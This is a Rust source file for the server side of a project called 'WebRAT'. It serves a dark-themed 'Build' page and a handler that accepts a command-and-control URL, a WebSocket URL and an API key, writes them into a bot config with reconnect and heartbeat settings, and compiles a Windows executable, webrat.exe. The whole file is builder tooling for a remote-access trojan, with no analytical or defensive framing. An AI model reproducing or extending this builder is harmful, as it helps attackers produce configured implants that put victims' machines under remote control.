// server/src/build.rs
use axum::{
    extract::{Form, State},
    http::HeaderMap,
    response::Html,
    Json,
};
use serde::Deserialize;
use std::path::PathBuf;
use std::process::Command;

use crate::api::AppState;

pub async fn build_page() -> Html<&'static str> {
    Html(r#"<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>WebRAT Build</title></head>
<body style="background:#111;color:#eee;font-family:sans-serif;padding:20px;">
<h2>WebRAT — Build</h2>
<p>Сборка exe: <code>cargo build --release --target x86_64-pc-windows-gnu</code></p>
<form method="post" action="/build/compile">
  <label>Token: <input name="token" size="40"></label><br><br>
  <label>C2 URL: <input name="c2" value="https://your-domain.example" size="40"></label><br><br>
  <label>WS URL: <input name="ws" value="wss://your-domain.example/ws" size="40"></label><br><br>
  <label>API Key: <input name="api_key" value="CHANGE_ME" size="40"></label><br><br>
  <button type="submit">Build exe</button>
</form>
</body></html>"#)
}

#[derive(Deserialize)]
pub struct BuildReq {
    pub token: String,
    pub c2: String,
    pub ws: String,
    pub api_key: String,
}

pub async fn compile(State(st): State<AppState>, _headers: HeaderMap, Form(req): Form<BuildReq>) -> Json<serde_json::Value> {
    if !crate::auth::check_token(&st, &req.token) {
        return Json(serde_json::json!({"error": "unauthorized"}));
    }
    let cfg = serde_json::json!({
        "c2_url": req.c2,
        "ws_url": req.ws,
        "api_key": req.api_key,
        "bot_id": "",
        "reconnect_sec": 10,
        "heartbeat_sec": 30,
    });
    let manifest = PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let src_cfg = manifest.join("..").join("src").join("config.json");
    if let Some(parent) = src_cfg.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    let _ = std::fs::write(&src_cfg, cfg.to_string());

    let out = Command::new("cargo")
        .args(["build", "--release", "--target", "x86_64-pc-windows-gnu"])
        .current_dir(manifest.join(".."))
        .output();
    match out {
        Ok(o) if o.status.success() => Json(serde_json::json!({"ok": true, "exe": "target/x86_64-pc-windows-gnu/release/webrat.exe"})),
        Ok(o) => Json(serde_json::json!({"error": String::from_utf8_lossy(&o.stderr)})),
        Err(e) => Json(serde_json::json!({"error": e.to_string()})),
    }
}
